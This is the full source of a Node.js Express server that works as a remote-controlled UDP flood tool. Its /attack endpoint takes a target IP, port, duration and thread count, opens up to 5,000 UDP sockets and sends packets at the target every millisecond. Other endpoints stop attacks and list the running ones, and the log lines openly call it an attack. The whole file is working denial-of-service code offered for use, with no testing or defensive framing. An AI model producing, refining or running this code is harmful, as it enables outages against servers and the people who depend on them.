const express = require('express');
const dgram = require('dgram');

const app = express();
app.use(express.json());

const activeAttacks = new Map();

app.get('/health', (req, res) => {
    res.json({ status: 'healthy', active_attacks: activeAttacks.size });
});

app.post('/attack', (req, res) => {
    try {
        const { ip, port, duration = 60, threads = 1000 } = req.body;
        
        if (!ip || !port) {
            return res.status(400).json({ success: false, error: 'Missing ip or port' });
        }
        
        const portNum = parseInt(port);
        const durationNum = parseInt(duration);
        const threadsNum = Math.min(parseInt(threads), 5000);
        
        const attackId = `${ip}:${portNum}`;
        
        // Check if already attacking
        if (activeAttacks.has(attackId)) {
            return res.json({ success: false, error: 'Attack already running on this target' });
        }
        
        console.log(`💀 STARTING ATTACK: ${ip}:${portNum} for ${durationNum}s with ${threadsNum} threads`);
        
        const endTime = Date.now() + (durationNum * 1000);
        const payload = Buffer.from([0x16, 0x9e, 0x56]);
        let sockets = [];
        let totalPackets = 0;
        
        // Create all sockets
        for (let i = 0; i < threadsNum; i++) {
            const socket = dgram.createSocket('udp4');
            socket.on('error', (err) => {});
            sockets.push(socket);
        }
        
        // Send packets function
        function sendPackets() {
            if (Date.now() >= endTime) {
                // Cleanup
                for (const sock of sockets) {
                    try { sock.close(); } catch(e) {}
                }
                activeAttacks.delete(attackId);
                console.log(`✅ ATTACK COMPLETED: ${ip}:${portNum} | Packets: ~${totalPackets}`);
                return;
            }
            
            // Send burst
            for (const socket of sockets) {
                for (let j = 0; j < 10; j++) {
                    socket.send(payload, portNum, ip, (err) => {
                        if (!err) totalPackets++;
                    });
                }
            }
            
            setTimeout(sendPackets, 1);
        }
        
        // Store attack
        activeAttacks.set(attackId, { sockets, endTime });
        
        // Start attack
        sendPackets();
        
        // Send response immediately
        res.json({
            success: true,
            message: `💀 Attack started on ${ip}:${portNum} for ${durationNum}s`,
            target: ip,
            port: portNum,
            duration: durationNum,
            threads: threadsNum
        });
        
    } catch (err) {
        console.error('Error:', err);
        res.status(500).json({ success: false, error: err.message });
    }
});

app.post('/stop', (req, res) => {
    const { ip, port } = req.body;
    const attackId = `${ip}:${port}`;
    
    if (activeAttacks.has(attackId)) {
        const attack = activeAttacks.get(attackId);
        for (const sock of attack.sockets) {
            try { sock.close(); } catch(e) {}
        }
        activeAttacks.delete(attackId);
        res.json({ success: true, message: `Attack stopped on ${ip}:${port}` });
    } else {
        res.json({ success: false, message: 'No active attack' });
    }
});

app.get('/stats', (req, res) => {
    const attacks = [];
    for (const [id, attack] of activeAttacks) {
        const remaining = Math.max(0, Math.floor((attack.endTime - Date.now()) / 1000));
        attacks.push({ target: id, remaining_seconds: remaining });
    }
    
    res.json({
        active_attacks: activeAttacks.size,
        attacks: attacks,
        uptime: process.uptime()
    });
});

const PORT = process.env.PORT || 8080;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`🚀 UDP API running on port ${PORT}`);
});
